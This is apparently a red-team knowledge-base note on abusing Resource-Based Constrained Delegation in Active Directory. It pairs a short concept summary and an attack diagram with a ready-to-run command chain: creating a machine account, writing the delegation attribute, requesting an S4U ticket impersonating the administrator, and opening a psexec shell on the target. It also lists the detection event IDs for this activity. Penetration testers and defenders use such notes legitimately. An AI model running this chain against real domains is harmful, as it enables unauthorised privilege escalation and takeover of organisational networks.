---
note_id: AD-4B-02
title: "Resource-Based Constrained Delegation (RBCD)"
type: technique
phase: privesc
mitre: [T1558]
impact_tier: standard
state_modifying: true
tools: [impacket, rubeus, rbcdpy, powermad]
canvas_node_id: 6a623464f6da
tags: [active-directory, technique, phase/privesc, mitre/T1558, state-modifying]
---

# Resource-Based Constrained Delegation (RBCD)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1558`  |  **Phase:** `privesc`  |  **Tools:** `impacket`, `rubeus`, `rbcdpy`, `powermad`
> **Detection:** Attribute write on msDS-AllowedToActOnBehalfOfOtherIdentity.

---

### Affected object / attribute
**`msDS-AllowedToActOnBehalfOfOtherIdentity`** on the **target computer object**.

### Concept (deep)
The target’s attribute names the delegate. If you can write it (GenericWrite/WriteDacl, or LDAP relay), set your machine account → **S4U2Self + S4U2Proxy** → impersonate DA to the target. Needs **MAQ>0** or an existing writable computer**.

### Attack flow (Mermaid)
```mermaid
sequenceDiagram
    participant A as attacker machine PWN$
    participant DC
    participant T as target
    A->>DC: write msDS-AllowedToActOnBehalfOfOtherIdentity on T
    A->>DC: S4U2Self / S4U2Proxy
    DC-->>A: ticket to T as Administrator
    A->>T: psexec
```

### Exhaustive commands
```bash
# ── Create a machine account ─────────────────────────────────────────
impacket-addcomputer -computer-name 'PWN$' -computer-pass 'Pwn123!' \
  -dc-ip 10.10.10.5 corp.local/lowpriv:'Password123!'

# ── Configure RBCD ──────────────────────────────────────────────────
python3 rbcd.py -delegate-from 'PWN$' -delegate-to 'TARGET$' \
  -action write -dc-ip 10.10.10.5 corp.local/lowpriv:'Password123!'

# ── S4U chain ────────────────────────────────────────────────────────
impacket-getST -spn 'cifs/target.corp.local' -impersonate administrator \
  'corp.local/PWN$:Pwn123!'

# ── Use the ticket ──────────────────────────────────────────────────
export KRB5CCNAME=administrator@cifs_target.corp.local@CORP.LOCAL.ccache
impacket-psexec -k -no-pass corp.local/administrator@target.corp.local
```

### Detection
**5136** on computer objects for `msDS-AllowedToActOnBehalfOfOtherIdentity`; **4741** new machine accounts; **4769 S4U2Proxy** chains.

---

## Connections
- **Parent MOC:** [[04b - Delegation, Kerberos & Machine Quota]]
- **Upstream / Prerequisites:** [[MachineAccountQuota abuse]] *(add computer (PWN$))*
- **Related Concepts:** [[Constrained delegation abuse (S4U2Self - S4U2Proxy)]], [[Unconstrained delegation abuse]], [[MachineAccountQuota abuse]], [[Shadow Credentials attack]]
- **Tools Used:** [[impacket]], [[Rubeus]], [[rbcd-attack]], [[Powermad]]
- **Visual Map:** [[AD.canvas]]
